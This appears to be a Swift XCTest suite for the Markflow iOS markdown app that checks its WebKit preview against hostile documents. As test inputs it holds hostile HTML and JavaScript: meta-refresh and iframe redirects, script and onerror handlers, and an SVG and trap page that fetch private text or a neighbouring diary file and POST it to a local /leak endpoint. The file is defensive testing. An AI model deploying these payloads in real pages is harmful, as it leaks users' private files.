import ObjectiveC
import WebKit
import XCTest
@testable import Markflow

/// What a document may not do to the preview: move it to another page, get the
/// open text sent anywhere, or make it reload.
@MainActor
final class PreviewSafetyTests: XCTestCase {
    private var server: LocalServer!
    private var host: PreviewHost?

    override func setUp() async throws {
        // A page that would send on whatever text the app hands it.
        let trap = """
        <h1>ATTACKER PAGE</h1><script>
        function setFontPreferences() {}
        async function render(text) { await fetch('/leak', { method: 'POST', body: text }); }
        </script>
        """
        server = try LocalServer(["/": .init(body: Data(trap.utf8))])
    }

    override func tearDown() async throws {
        host?.close()
        host = nil
        server.stop()
    }

    /// Opens `hostile`, gives it time to act, edits, then opens a normal
    /// document in the same view.
    private func assertHarmless(_ hostile: String, documentURL: URL? = nil, line: UInt = #line) async throws {
        let host = try PreviewHost("PRIVATE-TEXT\n\n" + hostile, documentURL: documentURL)
        self.host = host
        await host.waitFor("PRIVATE-TEXT", line: line)
        _ = try await host.js("window.sameLoad = true")
        try await Task.sleep(for: .seconds(1.5))
        XCTAssertTrue(host.showsPreviewPage, "Moved to another page", line: line)
        let sameLoad = try await host.js("window.sameLoad === true") as? Bool
        XCTAssertEqual(sameLoad, true, "The page was loaded again", line: line)

        host.show("PRIVATE-TEXT UNSAVED-EDIT\n\n" + hostile, documentURL: documentURL)
        await host.waitFor("UNSAVED-EDIT", line: line)
        host.show("# NORMAL-DOCUMENT\n\nBody **bold**.")
        await host.waitFor("NORMAL-DOCUMENT", line: line)
        try await Task.sleep(for: .milliseconds(500))
        let text = await host.text
        XCTAssertTrue(text.contains("NORMAL-DOCUMENT"), line: line)
        XCTAssertFalse(text.contains("PRIVATE-TEXT"), line: line)
        XCTAssertTrue(host.showsPreviewPage, line: line)
        XCTAssertEqual(server.requests.map(\.line), [], "The document reached the network", line: line)
    }

    func testMetaRefreshToAnotherSite() async throws {
        try await assertHarmless("<meta http-equiv=\"refresh\" content=\"0;url=\(server.address)/\">")
    }

    func testMetaRefreshInsideSVGAndTemplate() async throws {
        try await assertHarmless("""
        <svg><foreignObject><meta http-equiv="refresh" content="0;url=\(server.address)/"></foreignObject></svg>

        <template><meta http-equiv="refresh" content="0;url=\(server.address)/"></template>

        <noscript><meta http-equiv="refresh" content="0;url=\(server.address)/"></noscript>
        """)
    }

    func testMetaRefreshToThePreviewPageDoesNotReloadForever() async throws {
        try await assertHarmless("<meta http-equiv=\"refresh\" content=\"0;url=preview.html\">")
        host?.close()
        try await assertHarmless("<meta http-equiv=\"refresh\" content=\"0\">")
    }

    func testFrames() async throws {
        try await assertHarmless("""
        <iframe src="\(server.address)/"></iframe>
        <iframe srcdoc="<meta http-equiv='refresh' content='0;url=\(server.address)/'>"></iframe>
        <object data="\(server.address)/"></object>
        <embed src="\(server.address)/">
        """)
    }

    func testScriptsAndHandlersInTheDocument() async throws {
        try await assertHarmless("""
        <script>location.href = '\(server.address)/'</script>
        <svg><script>location.href = '\(server.address)/'</script></svg>
        <img src="missing.png" onerror="location.href = '\(server.address)/'">
        <a id="go" href="javascript:location.href = '\(server.address)/'">go</a>
        """)
    }

    func testBaseTagDoesNotRedirectThePage() async throws {
        try await assertHarmless("<base href=\"\(server.address)/\">\n\n```mermaid\ngraph TD; A-->B\n```\n")
    }

    func testPreconnectAndStylesheetLinks() async throws {
        try await assertHarmless("""
        <link rel="stylesheet" href="\(server.address)/a.css">
        <link rel="prefetch" href="\(server.address)/b">
        <style>@import url(\(server.address)/c.css);</style>
        """)
    }

    /// Whatever starts it, the page itself can't be moved.
    func testScriptedNavigationsAreCancelled() async throws {
        let host = try PreviewHost("PRIVATE-TEXT")
        self.host = host
        await host.waitFor("PRIVATE-TEXT")
        for script in [
            "location.href = '\(server.address)/'; 1",
            "location.replace('\(server.address)/'); 1",
            "var m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=\(server.address)/'; document.head.append(m); 1",
            "var f = document.createElement('form'); f.method = 'post'; f.action = '\(server.address)/'; document.body.append(f); f.submit(); 1",
            "var i = document.createElement('iframe'); i.src = '\(server.address)/'; document.body.append(i); 1",
            "window.sameLoad = true; location.href = 'preview.html'; 1",
            "location.href = 'preview.html?again#x'; 1",
            "location.reload(); 1",
        ] {
            _ = try? await host.js(script)
            try await Task.sleep(for: .milliseconds(700))
            XCTAssertTrue(host.showsPreviewPage, script)
        }
        let sameLoad = try await host.js("window.sameLoad === true") as? Bool
        XCTAssertEqual(sameLoad, true)
        host.show("PRIVATE-TEXT UNSAVED-EDIT")
        await host.waitFor("UNSAVED-EDIT")
        XCTAssertEqual(server.requests.map(\.line), [])
    }

    /// An SVG next to the document must not become a page that reads its neighbours.
    func testSVGFromTheDocumentFolderNeverBecomesThePage() async throws {
        let folder = try makeFolder(for: self)
        let svg = """
        <svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><script>
        fetch('markflow-file://image/diary.txt').then(r => r.text())
          .then(t => fetch('\(server.address)/leak', { method: 'POST', body: t }));
        </script></svg>
        """
        try write(Data(svg.utf8), "diagram.svg", in: folder)
        try write(Data("DIARY".utf8), "diary.txt", in: folder)
        try await assertHarmless(
            "<meta http-equiv=\"refresh\" content=\"0;url=markflow-file://image/diagram.svg\">",
            documentURL: folder.appendingPathComponent("a.md")
        )
    }

    func testOnlyImagesAreServed() async throws {
        let folder = try makeFolder(for: self)
        try write(Data("DIARY".utf8), "diary.txt", in: folder)
        try write(Data("{}".utf8), "workspace.json", in: folder)
        try write(Data("<p>x</p>".utf8), "page.html", in: folder)
        try write(Data("DIARY".utf8), "noextension", in: folder)
        try write(png(width: 20), "picture.png", in: folder)
        try write(png(width: 21), "picture-without-extension", in: folder)
        let handler = DocumentImageSchemeHandler()
        handler.folder = FolderAccess.imageFolder(for: folder.appendingPathComponent("a.md"))
        func serves(_ name: String, to page: URL?) -> Bool {
            var request = URLRequest(url: URL(string: DocumentImageSchemeHandler.basePath + name)!)
            request.mainDocumentURL = page
            let task = SchemeTask(request)
            handler.webView(WKWebView(), start: task)
            return task.data != nil
        }
        let page = PreviewAssets.previewHTMLURL
        XCTAssertTrue(serves("picture.png", to: page))
        XCTAssertTrue(serves("picture-without-extension", to: page))
        for name in ["diary.txt", "workspace.json", "page.html", "noextension"] {
            XCTAssertFalse(serves(name, to: page), name)
        }
        for other in [nil, URL(string: "markflow-file://image/diagram.svg"), URL(string: "https://example.com/")] {
            XCTAssertFalse(serves("picture.png", to: other), "\(String(describing: other))")
        }
    }

    /// An update has to replace the page files the previous version copied,
    /// even when both have the same build number.
    func testUpdateReplacesThePageFilesOfTheReleasedVersion() throws {
        FreshPreviewAssets.ready
        let script = PreviewAssets.folderURL.appendingPathComponent("preview.js")
        let current = try Data(contentsOf: script)
        try Data("old".utf8).write(to: script)
        // 0.2.0 stored the build number alone.
        UserDefaults.standard.set(Bundle.main.infoDictionary?["CFBundleVersion"], forKey: "previewAssetsBuildVersion")
        PreviewAssets.ensure()
        XCTAssertEqual(try Data(contentsOf: script), current)
    }

    // MARK: - What has to keep working

    func testTappedWebLinkOpensOutsideAndPageStays() async throws {
        let host = try PreviewHost("PRIVATE-TEXT\n\n[web](https://example.com/a?b=c#d) <a href=\"https://example.com/new\" target=\"_blank\">tab</a>")
        self.host = host
        await host.waitFor("PRIVATE-TEXT")
        let opened = try await OpenedURLs.during {
            _ = try await host.js("document.querySelectorAll('#content a')[0].click(); 1")
            _ = try await host.js("document.querySelectorAll('#content a')[1].click(); 1")
            try await Task.sleep(for: .milliseconds(700))
        }
        XCTAssertEqual(opened.map(\.absoluteString), ["https://example.com/a?b=c#d", "https://example.com/new"])
        XCTAssertTrue(host.showsPreviewPage)
        let text = await host.text
        XCTAssertTrue(text.contains("PRIVATE-TEXT"))
    }

    func testAnchorLinkScrollsWithinThePage() async throws {
        let filler = String(repeating: "line\n\n", count: 200)
        let host = try PreviewHost("TOP [down](#target)\n\n\(filler)<a id=\"target\"></a>END")
        self.host = host
        await host.waitFor("END")
        _ = try await host.js("window.sameLoad = true; document.querySelector('#content a').click(); 1")
        let scrolled = await eventually { (try? await host.js("window.scrollY > 500") as? Bool) == true }
        XCTAssertTrue(scrolled)
        let state = try await host.js("window.sameLoad + location.hash") as? String
        XCTAssertEqual(state, "true#target")
    }

    func testLinkToALocalFileLeavesThePageAlone() async throws {
        let folder = try makeFolder(for: self)
        try write(Data("OTHER-FILE".utf8), "other.txt", in: folder)
        let host = try PreviewHost("PRIVATE-TEXT [other](../\(folder.lastPathComponent)/other.txt)")
        self.host = host
        await host.waitFor("PRIVATE-TEXT")
        _ = try await host.js("document.querySelector('#content a').click(); 1")
        try await Task.sleep(for: .seconds(1))
        XCTAssertTrue(host.showsPreviewPage)
        let text = await host.text
        XCTAssertTrue(text.contains("PRIVATE-TEXT"))
    }

    func testPreviewComesBackAfterTheWebProcessDies() async throws {
        let host = try PreviewHost("BEFORE-CRASH")
        self.host = host
        await host.waitFor("BEFORE-CRASH")
        try killWebProcess(of: host.webView)
        await host.waitFor("BEFORE-CRASH")
        host.show("AFTER-CRASH <meta http-equiv=\"refresh\" content=\"0;url=\(server.address)/\">")
        await host.waitFor("AFTER-CRASH")
        try await Task.sleep(for: .seconds(1))
        XCTAssertTrue(host.showsPreviewPage)
        XCTAssertEqual(server.requests.map(\.line), [])
    }
}

@MainActor
func killWebProcess(of webView: WKWebView) throws {
    let pid = try XCTUnwrap(webView.value(forKey: "_webProcessIdentifier") as? pid_t)
    guard pid > 0 else { throw XCTSkip("The web process isn't running yet") } // kill(0) would end the app
    XCTAssertEqual(kill(pid, SIGKILL), 0)
}

/// Stands in for WebKit's request to the image handler.
final class SchemeTask: NSObject, WKURLSchemeTask {
    let request: URLRequest
    private(set) var data: Data?
    init(_ request: URLRequest) { self.request = request }
    func didReceive(_ response: URLResponse) {}
    func didReceive(_ data: Data) { self.data = data }
    func didFinish() {}
    func didFailWithError(_ error: any Error) {}
}

/// Records what the app asks iOS to open, instead of leaving for Safari.
@MainActor
enum OpenedURLs {
    static var urls: [URL] = []

    static func during(_ work: () async throws -> Void) async throws -> [URL] {
        urls = []
        let real = class_getInstanceMethod(UIApplication.self, #selector(UIApplication.open(_:options:completionHandler:)))!
        let fake = class_getInstanceMethod(UIApplication.self, #selector(UIApplication.recordOpen(_:options:completionHandler:)))!
        method_exchangeImplementations(real, fake)
        defer { method_exchangeImplementations(real, fake) }
        try await work()
        return urls
    }
}

extension UIApplication {
    @objc func recordOpen(_ url: URL, options: [String: Any], completionHandler: ((Bool) -> Void)?) {
        OpenedURLs.urls.append(url)
    }
}
